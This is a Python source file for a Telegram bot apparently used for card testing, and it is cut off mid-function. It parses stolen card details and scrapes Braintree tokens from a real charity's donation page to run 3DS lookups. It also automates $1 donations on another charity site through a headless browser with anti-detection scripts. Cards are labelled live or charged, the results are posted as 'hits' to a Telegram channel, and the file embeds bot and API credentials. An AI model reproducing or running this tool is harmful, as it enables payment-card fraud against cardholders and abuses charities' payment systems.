#!/usr/bin/env python3
# ============================================================
#  main.py — GiveWP Square + Braintree 3DS Checker (final)
# ============================================================

import telebot
from telebot.async_telebot import AsyncTeleBot
from telebot import types
import os
import re
import sys
import time
import random
import string
import asyncio
import httpx
import json
import base64
from urllib.parse import urlparse
from fake_useragent import UserAgent
from datetime import datetime
from faker import Faker

from telethon import TelegramClient, functions, types as tl_types
from telethon.sessions import StringSession
from telethon.errors import (
    InviteRequestSentError, ChannelPrivateError, FloodWaitError,
    UsernameNotOccupiedError, UsernameInvalidError, ChatAdminRequiredError,
    AuthKeyUnregisteredError, RPCError,
)
from telethon.tl.functions.channels import JoinChannelRequest
from telethon.tl.functions.messages import ImportChatInviteRequest, CheckChatInviteRequest

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

fake = Faker()

# ═══════════════════ Telethon API ═══════════════════
TG_API_ID = 38931013
TG_API_HASH = "706997d42dd0e79e3d12debc1816001b"
TG_SESSION_FILE = "session.txt"

# ==================== Braintree Config ====================
SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"

STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "NOT_ENROLLED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}
STATUS_EMOJI = {"PASSED": "✅", "OTP_REQUIRED": "🔐", "NOT_ENROLLED": "⚠️",
                "DECLINED": "🚫", "FAILED": "❌", "ERROR": "❌"}

# ==================== Square Config ====================
SQUARE_DEFAULT_URL = "https://www.andrewscenter.com/donate/"

# ==================== Settings ====================
TOKEN = '8840828420:AAEzYToODDQIt-gSl89FmaDNhytOH9t4W6M'
ADMINS = [6843321125]
VIP_USERS = {}
ALL_USERS = set()
stop_users = {}
last_check_time = {}
ANTI_SPAM_SECONDS = 7
CODES = {}
pending_files = {}
hit_counter = 0
HIT_CHAT_ID = -1002429830194
VIP_FILE_LIMIT = 2000
SPLIT_MIN_PER_PART = 300

SCR_LIMITS = {"free": 10000, "vip": 50000, "admin": 100000}
BIN_CACHE = {}
SQUARE_PW_LOCK = asyncio.Lock()
SQUARE_URL_FILE = "square_url.txt"

bot = AsyncTeleBot(TOKEN, parse_mode="HTML")

def kb(rows):
    return json.dumps({"inline_keyboard": rows})

# ==================== Telethon ====================
tg_client = None
tg_lock = asyncio.Lock()

def _load_session():
    if os.path.exists(TG_SESSION_FILE):
        try:
            with open(TG_SESSION_FILE, "r") as f:
                return f.read().strip()
        except Exception:
            return None
    return None

async def init_telethon():
    global tg_client
    if not TG_API_ID or not TG_API_HASH: return False
    s = _load_session()
    if not s: return False
    try:
        try: StringSession(s)
        except Exception: return False
        tg_client = TelegramClient(StringSession(s), TG_API_ID, TG_API_HASH)
        await tg_client.connect()
        if not await tg_client.is_user_authorized():
            await tg_client.disconnect()
            tg_client = None
            return False
        return True
    except Exception:
        tg_client = None
        return False

async def reload_telethon(new_session):
    global tg_client
    async with tg_lock:
        if tg_client:
            try: await tg_client.disconnect()
            except Exception: pass
            tg_client = None
        with open(TG_SESSION_FILE, "w") as f:
            f.write(new_session)
        return await init_telethon()

# ==================== Card Regex ====================
CARD_REGEX = re.compile(
    r'(?<!\d)(\d{12,19})\s*[|:/\s]\s*(\d{1,2})\s*[|:/\s]\s*(\d{2,4})\s*[|:/\s]\s*(\d{3,4})(?!\d)'
)

def normalize_card(card):
    parts = card.split("|")
    if len(parts) < 4: return None
    try:
        num, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(num) < 12 or len(num) > 19 or not num.isdigit(): return None
        m = int(mm)
        if m < 1 or m > 12: return None
        if len(yy) == 2: yy = "20" + yy
        if len(yy) != 4: return None
        y = int(yy)
        if y < 2000 or y > 2099: return None
        if len(cvv) < 3 or len(cvv) > 4 or not cvv.isdigit(): return None
        return f"{num}|{m:02d}|{yy}|{cvv}"
    except Exception:
        return None

def is_expired(card):
    try:
        p = card.split("|")
        m = int(p[1]); y = int(p[2])
        now = datetime.now()
        return y < now.year or (y == now.year and m < now.month)
    except Exception:
        return True

def extract_cards_from_text(text):
    out = []
    for m in CARD_REGEX.finditer(text):
        n, mm, yy, cvv = m.groups()
        c = normalize_card(f"{n}|{mm}|{yy}|{cvv}")
        if c: out.append(c)
    return out

# ==================== BIN ====================
async def get_bin_info(bin_number):
    if bin_number in BIN_CACHE: return BIN_CACHE[bin_number]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            brand = data.get("scheme") or data.get("brand") or data.get("type")
            card_type = data.get("type") or data.get("card_type")
            bank = data.get("bank", {}).get("name") if isinstance(data.get("bank"), dict) else data.get("bank")
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not bank: bank = data.get("issuer") or data.get("bank_name")
            if not country: country = data.get("country_name")
            if brand or bank or country:
                result = (f"{brand or 'Unknown'} - {card_type or 'Unknown'}", bank or "Unknown", country or "Unknown")
                BIN_CACHE[bin_number] = result
                return result
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown", "Unknown", "Unknown"

async def get_country_code(bin_number):
    if bin_number in BIN_CACHE:
        return BIN_CACHE[bin_number][2]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not country: country = data.get("country_name")
            if country: return country
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown"

# ==================== Premium Emoji ====================
PREMIUM_EMOJI_IDS = {
    "⚡": "6037229996622225123", "📌": "6037597564218384009", "🤖": "6039619012051082706",
    "🔥": "5206607081334906820", "💳": "5445353829304387411", "💵": "5197434882321567830",
    "❌": "6039615816595414817", "⏱": "5382194935057372936", "🏦": "5332455502917949981",
    "🌐": "5447410659077661506", "👤": "6041709716231429926", "🛡": "5197288647275071607",
    "👑": "5256143829672672750", "🔗": "5933844889652432294", "📊": "5231200819986047254",
    "🚀": "5195033767969839232", "💎": "5352836170709474118", "✅": "6034891730526935918",
    "👥": "6046639187636003094", "🦾": "6042051651462766312", "🌟": "5956369596528204273",
    "💰": "6125337376639161874", "🎉": "6039789659691688114", "🔈": "5388632425314140043",
    "😂": "5352615886131831104", "⭐": "6034999602925542852", "🎺": "5929509352095354418",
    "👁": "5976794472418121581", "💀": "5976323628038363401", "🛑": "5260293700088511294",
    "🧹": "5260293700088511294", "📁": "5260293700088511294", "🔧": "6026056450223116307",
    "📤": "6026056450223116307", "📥": "6026056450223116307", "😱": "5222466772061436244",
    "🎁": "6026316531967726726", "⏸": "6026056450223116307", "💸": "5231449120635370684",
    "🛍": "5229064374403998351", "🔜": "5440621591387980068", "⏹": "5359543311897998264",
    "ADMIN": "6125216237086579378", "GATE": "5929335569128623821", "BOT": "6039619012051082706",
    "VIP": "6039601162167000043", "TOOLS": "6026056450223116307",
    "⛔": "6041670868252237690", "⏺": "6026056450223116307", "😬": "6125216237086579378",
    "💸️": "6122682287986317242",
    # New Emojis from Kovak
    "📋": "5978964719392787593",
    "💳": "6039865126562045904",
    "🧪": "5967643103996158855",
    "⚠️": "5420323339723881652"
}

def premium_emoji(text):
    if not text: return text
    result = text
    for emoji in sorted(PREMIUM_EMOJI_IDS.keys(), key=len, reverse=True):
        if emoji in result:
            result = result.replace(emoji, f'<tg-emoji emoji-id="{PREMIUM_EMOJI_IDS[emoji]}">{emoji}</tg-emoji>')
    return result

def get_user_status(user_id):
    if user_id in ADMINS: return "Admin 👑"
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return "Premium 💎"
    return "Free User 🤖"

def get_scr_limit(user_id):
    if user_id in ADMINS: return SCR_LIMITS["admin"]
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return SCR_LIMITS["vip"]
    return SCR_LIMITS["free"]

# ==================== Ban ====================
BLOCK_FILE = "blockusers.txt"
def load_blocked():
    if not os.path.exists(BLOCK_FILE):
        open(BLOCK_FILE, "w").close(); return set()
    with open(BLOCK_FILE, "r") as f:
        return set(l.strip() for l in f if l.strip())
def save_blocked(s):
    with open(BLOCK_FILE, "w") as f:
        for uid in s: f.write(f"{uid}\n")
def is_banned(uid): return str(uid) in load_blocked()
def add_ban(uid):
    s = load_blocked(); s.add(str(uid)); save_blocked(s)
def remove_ban(uid):
    s = load_blocked(); s.discard(str(uid)); save_blocked(s)
def banned_guard(message):
    if is_banned(message.from_user.id):
        try: asyncio.create_task(bot.reply_to(message, premium_emoji("⛔ You can no longer use the bot. Please contact the admin.")))
        except Exception: pass
        return True
    return False

# ==================== Braintree (New Module) ====================
def bt_lookup_bin(bin_num):
    try:
        r = httpx.get(
            f"https://lookup.binlist.net/{bin_num}",
            headers={'Accept-Version': '3', 'User-Agent': 'Mozilla/5.0'},
            timeout=5
        )
        data = r.json()
        scheme = data.get('scheme', 'UNKNOWN').upper()
        card_type = data.get('type', 'UNKNOWN').upper()
        bank = data.get('bank', {}).get('name', 'GENERIC').upper()
        country_code = data.get('country', {}).get('alpha2', 'XX').upper()
        prepaid = data.get('prepaid', False)
        return f"{scheme} {card_type} - {bank} ({country_code})" + (" | PREPAID" if prepaid else "")
    except Exception:
        return "UNKNOWN BIN"

def bt_detect_brand(cc):
    if cc.startswith("4"): return "VISA"
    if cc.startswith("5"): return "MASTERCARD"
    if cc.startswith("3"): return "AMEX"
    return "DISCOVER"

class BraintreeChecker:
    def __init__(self):
        self.session = httpx.Client(timeout=30, headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        self.auth = None
        self.merch = None
        self.last_refresh = 0

    def refresh(self, force=False):
        now = time.time()
        if not force and self.auth and self.merch and (now - self.last_refresh) < 300:
            return True
        try:
            r = self.session.get(DONATE_URL, timeout=20)
            m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
            if not m:
                m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
            if m:
                token_b64 = m.group(1)
                decoded = base64.b64decode(token_b64).decode("utf-8")
                data = json.loads(decoded)
                auth = data.get("authorizationFingerprint", "")
                merch = data.get("merchantId", "")
                if auth and merch:
                    self.auth = auth
                    self.merch = merch
                    self.last_refresh = now
                    return True
        except Exception:
            pass
        return False

    def tokenize_card(self, cc, mm, yy, cvv):
        if len(yy) == 2: yy = "20" + yy
        query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
        }"""
        variables = {"input": {"creditCard": {"number": cc, "expirationMonth": mm,
                     "expirationYear": yy, "cvv": cvv}, "options": {"validate": False}}}
        headers = {"User-Agent": fake.user_agent(), "Accept": "application/json",
                   "Authorization": f"Bearer {self.auth}", "Braintree-Version": "2018-05-10",
                   "Content-Type": "application/json"}
        body = {"clientSdkMetadata": {"source": "client", "integration": "custom",
                "sessionId": str(fake.uuid4())}, "query": query, "variables": variables,
                "operationName": "TokenizeCreditCard"}
        try:
            resp = self.session.post(BRAINTREE_GRAPHQL, headers=headers, json=body, timeout=30)
            data = resp.json()
            if "errors" in data:
                return None, None, None, data["errors"][0].get("message", "Unknown")
            token = data["data"]["tokenizeCreditCard"]["token"]
            ci = data["data"]["tokenizeCreditCard"]["creditCard"]
            return token, ci.get("last4", ""), ci.get("brandCode", "VISA"), None
        except Exception as e:
            return None, None, None, str(e)[:80]

    def lookup_3ds(self, token, cc):
        url = f"{BRAINTREE_API}/merchants/{self.merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
        payload = {
            "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
            "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
            "browserScreenHeight": 800, "browserScreenWidth": 360,
            "browserTimeZone": -345, "deviceChannel": "Browser",
            "additionalInfo": {"ipAddress": fake.ipv4(), "billingLine1": "New York",
                "billingCity": "New York", "billingState": "NY", "billingPostalCode": "10080",
                "billingCountryCode": "US", "billingPhoneNumber": "998773772",
                "billingGivenName": "John", "billingSurname": "Doe",
                "email": f"john{random.randint(100, 999)}@gmail.com"},
            "bin": cc[:6], "dfReferenceId": f"0_{fake.uuid4()}",
            "clientMetadata": {"requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
                "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                "issuerDeviceDataCollectionResult": True},
            "authorizationFingerprint": self.auth,
            "braintreeLibraryVersion": "braintree/web/3.115.1",
            "_meta": {"merchantAppId": "cllsupport.org.uk", "platform": "web",
                "sdkVersion": "3.115.1", "source": "client", "integration": "custom",
                "integrationType": "custom", "sessionId": str(fake.uuid4())},
        }
        try:
            resp = self.session.post(url, headers={"User-Agent": fake.user_agent(),
                "Accept": "application/json", "Content-Type": "application/json"},
                json=payload, timeout=45)
            if resp.status_code in [200, 201] and resp.text.strip():
                return resp.json()
        except Exception:
            pass
        return {}

    def parse_status(self, lookup):
        try: return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
        except Exception:
            ls = json.dumps(lookup)
            for code in STATUS_MAP:
                if code in ls: return code
        return "no_response"

    def get_enrolled(self, lookup, result_code):
        try:
            e = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
            return {"Y": "ENROLLED", "N": "NOT_ENROLLED", "U": "UNKNOWN"}.get(e, "UNKNOWN")
        except Exception:
            pass
        emap = {"authenticate_successful": "ENROLLED", "authenticate_attempt_successful": "ENROLLED",
                "challenge_required": "ENROLLED", "authenticate_frictionless_failed": "ENROLLED",
                "lookup_card_error": "NOT_ENROLLED", "authenticate_rejected": "NOT_ENROLLED",
                "lookup_error": "NOT_ENROLLED", "authenticate_unavailable": "NOT_ENROLLED",
                "authenticate_error": "NOT_ENROLLED", "no_response": "UNKNOWN"}
        return emap.get(result_code, "UNKNOWN")

    def check_card(self, card_input):
        parts = card_input.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {'status': 'ERROR', 'message': 'INVALID_FORMAT', 'brand': 'UNKNOWN',
                    'last4': '0000', 'enrolled': 'N/A', 'time': 0}
        cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
        t0 = time.time()
        if not self.auth or not self.merch: self.refresh(force=True)
        token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token and self.refresh(force=True):
            token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token:
            return {'status': 'FAILED', 'message': err or 'TOKEN_FAILED',
                    'brand': bt_detect_brand(cc), 'last4': cc[-4:], 'enrolled': 'N/A',
                    'time': time.time() - t0}
        lookup = self.lookup_3ds(token, cc)
        rc = self.parse_status(lookup)
        return {'status': STATUS_MAP.get(rc, "UNKNOWN"), 'message': rc,
                'brand': brand, 'last4': last4, 'enrolled': self.get_enrolled(lookup, rc),
                'time': time.time() - t0}

bt_checker = BraintreeChecker()

# ==================== Square (GiveWP) ====================
def _load_square_url():
    if os.path.exists(SQUARE_URL_FILE):
        try:
            with open(SQUARE_URL_FILE) as f:
                u = f.read().strip()
            return u or SQUARE_DEFAULT_URL
        except Exception:
            return SQUARE_DEFAULT_URL
    return SQUARE_DEFAULT_URL

def _save_square_url(url):
    with open(SQUARE_URL_FILE, "w") as f:
        f.write(url)

class GiveWPSquareChecker:
    def __init__(self, target_url, timeout=180, headless=True, debug=False):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.debug = debug
        self.ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

    def _log(self, msg):
        if self.debug: print(f"[SQ] {msg}", flush=True)

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="wafabro657@gmail.com", first_name="Brop", last_name="Wafa",
                             address1="W23 W 236th Ave", address2="Kensington Gardens",
                             city="Schneider", state="CA", zip_code="90011", amount="1"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}/{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        async with async_playwright() as pw:
            if ws_endpoint:
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                browser = await pw.chromium.launch(headless=self.headless, args=[
                    "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                    "--disable-gpu", "--disable-software-rasterizer", "--disable-extensions",
                    "--single-process", "--no-zygote", "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ])
            try:
                ctx = await browser.new_context(
                    user_agent=self.ua, viewport={"width": 540, "height": 1170},
                    locale="en-US", timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)
                page = await ctx.new_page()
                captured = {"nonce": None}
                response_data = {"checkout_response": None}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m: captured["nonce"] = m.group(1)
                        except Exception: pass

                async def on_response(resp):
                    try:
                        if "givewp-route=donate" in resp.url:
                            response_data["checkout_response"] = await resp.text()
                    except Exception: pass

                async def intercept_donate(route):
                    request = route.request
                    if "givewp-route=donate" in request.url and request.method == "POST":
                        pd = request.post_data or ""
                        mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                        mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                        mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                        mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                        if mod != pd:
                            await route.continue_(post_data=mod)
                        else:
                            await route.continue_()
                    else:
                        await route.continue_()

                page.on("request", on_request)
                page.on("response", on_response)
                await ctx.route("**/*givewp-route=donate*", intercept_donate)

                await ctx.clear_cookies()
                await page.goto(self.target_url, wait_until="domcontentloaded", timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)
                await page.reload(wait_until="domcontentloaded", timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)

                give_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = f.url or ""
                        if "givewp-route=donation-form-view" in fu and "form-id=1720" in fu:
                            give_frame = f; break
                    if give_frame: break
                    await page.wait_for_timeout(500)
                if not give_frame:
                    for f in page.frames:
                        if "givewp-route=donation-form-view" in (f.url or ""):
                            give_frame = f; break
                if not give_frame:
                    return {"ok": False, "status": "ERROR", "message": "GiveWP iframe not found"}

                one_time_clicked = False
                for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                            'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                            'li:has-text("One Time")', '[data-value="one-time"]', 'input[value="one-time"]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(timeout=5000); one_time_clicked = True; break
                    except Exception: continue
                if not one_time_clicked:
                    try:
                        await give_frame.evaluate("""() => {
                            const all = document.querySelectorAll('*');
                            for (const el of all) {
                                const txt = (el.innerText || '').trim();
                                if (txt === 'One Time' && el.children.length === 0) { el.click(); return true; }
                            }
                            return false;
                        }""")
                    except Exception: pass
                await give_frame.wait_for_timeout(1500)

                for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click(); await give_frame.wait_for_timeout(200)
                            await loc.fill(""); await give_frame.wait_for_timeout(200)
                            await loc.type(amount, delay=50)
                            await give_frame.wait_for_timeout(500); break
                    except Exception: continue
                await give_frame.wait_for_timeout(1500)

                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button:has-text("Donate now")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible') && !s.className.includes('--start')) {
                                    if (s.querySelector('input[name="firstName"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass

                for sel, val in [('input[name="firstName"]', first_name),
                                 ('input[name="lastName"]', last_name),
                                 ('input[name="email"]', email)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(100)
                            await loc.fill(""); await loc.type(val, delay=30)
                    except Exception: pass
                await give_frame.wait_for_timeout(1500)
                for sel in ['button[type="submit"]:has-text("Continue")',
                            'button:has-text("Continue")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible')) {
                                    if (s.querySelector('input[name="address1"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass
                await give_frame.wait_for_timeout(2000)

                try: await give_frame.select_option('select[name="country"]', "US", timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(2000)
                for sel, val in [('input[name="address1"]', address1),
                                 ('input[name="address2"]', address2),
                                 ('input[name="city"]', city),
                                 ('input[name="zip"]', zip_code)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(100)
                            await loc.fill(""); await loc.type(val, delay=30)
                    except Exception: pass
                for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                    try:
                        s = give_frame.locator(sel).first
                        if await s.count() > 0:
                            await s.select_option(state, timeout=5000); break
                    except Exception: continue
                await give_frame.wait_for_timeout(1000)
                try: await give_frame.check('input#square', timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(3000)

                card_frame = None
                for _ in range(30):
                    for f in give_frame.child_frames:
                        if "single-card-" in (f.name or "") or "single-card-element" in (f.url or ""):
                            card_frame = f; break
                    if card_frame: break
                    await give_frame.wait_for_timeout(500)
                if not card_frame:
                    return {"ok": False, "status": "ERROR", "message": "card iframe not found"}

                async def type_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click(); await card_frame.wait_for_timeout(300)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await card_frame.wait_for_timeout(200)
                                await page.keyboard.type(value, delay=100)
                                await card_frame.wait_for_timeout(300)
                                await page.keyboard.press("Tab")
                                await card_frame.wait_for_timeout(800)
                                return True
                        except Exception: continue
                    return False

                await type_card(['#cardNumber', 'input[name="cardNumber"]'], card_number)
                await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
                await type_card(['#cvv', 'input[name="cvv"]'], cvv)

                await card_frame.wait_for_timeout(1000)
                for sel in ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                            'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                            'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]']:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0 and await loc.is_visible():
                            await loc.click(); await card_frame.wait_for_timeout(300)
                            await page.keyboard.type(zip_code, delay=100)
                            await card_frame.wait_for_timeout(300)
                            await page.keyboard.press("Tab"); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    if captured["nonce"]: break
                    try:
                        val = await give_frame.evaluate("""() => {
                            const inputs = document.querySelectorAll('input');
                            for (const inp of inputs) {
                                if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                            }
                            return null;
                        }""")
                        if val: captured["nonce"] = val; break
                    except Exception: pass
                await give_frame.wait_for_timeout(1000)

                submitted = False
                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button[type="submit"]', 'button:has-text("Donate now")']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); submitted = True; break
                    except Exception: continue
                if not submitted:
                    return {"ok": False, "status": "ERROR", "message": "submit button not found"}

                for i in range(60):
                    await page.wait_for_timeout(1000)
                    if response_data["checkout_response"]: break

                if response_data["checkout_response"]:
                    try:
                        j = json.loads(response_data["checkout_response"])
                        if j.get("type") == "redirect":
                            rurl = str(j.get("data", {}).get("redirectUrl", ""))
                            if "confirmation-receipt" in rurl:
                                rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                                return {"ok": True, "status": "CHARGE",
                                        "message": f"CHARGE 1.00$ (receipt: {rid})",
                                        "error_code": None, "nonce": captured["nonce"],
                                        "redirect_url": rurl}
                            return {"ok": False, "status": "DECLINED",
                                    "message": f"redirect (not receipt): {rurl[:100]}",
                                    "nonce": captured["nonce"]}
                        success = j.get("success", False)
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    return {"ok": True, "status": "LIVE",
                                            "message": "INSUFFICIENT_FUNDS",
                                            "error_code": ic, "detail": msg,
                                            "nonce": captured["nonce"]}
                                return {"ok": False, "status": "DECLINED", "message": ic,
                                        "error_code": ic, "detail": msg, "nonce": captured["nonce"]}
                        return {"ok": False, "status": "DECLINED",
                                "message": str(data)[:200] or "unknown",
                                "nonce": captured["nonce"]}
                    except Exception:
                        pass
                return {"ok": False, "status": "DECLINED", "message": "no response captured",
                        "nonce": captured["nonce"]}
            finally:
                await browser.close()

    def check_card(self, ccx):
        t0 = time.time()
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}
        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR", "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        cn, em, ey, cv = (p.strip() for p in parts[:4])
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(self._submit_async(cn, em, ey, cv))
            loop.close()
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}", "card": ccx,
                    "elapsed": round(time.time() - t0, 2)}
        result["card"] = ccx
        result["elapsed"] = round(time.time() - t0, 2)
        return result

square_semaphore = asyncio.Semaphore(2)

async def check_square_card(card_full):
    async with square_semaphore:
        loop = asyncio.get_event_loop()
        url = _load_square_url()
        def run():
            gw = GiveWPSquareChecker(url, debug=False, headless=True)
            return gw.check_card(card_full)
        return await loop.run_in_executor(None, run)

# ==================== Hit Sender ====================
async def send_hit(chat_id, hc, username, status_text, response, gateway_name):
    txt = f"""⚡ 𝗵𝗶𝘁 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱 #{hc} 📌
- - - - - - - - - - - - - - - - - - - - - -
⚡ 𝐔𝐬𝐞𝐫: @{username}
⚡ 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
⚡ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: {gateway_name}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1"""
    try: await bot.send_message(HIT_CHAT_ID, premium_emoji(txt))
    except Exception: pass

# ==================== Formatters ====================
async def format_braintree_response(card_full, result_dict, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result_dict.get('status', 'ERROR')
    message = result_dict.get('message', '')
    mapping = {'authenticate_successful': ('Passed', '✅'),
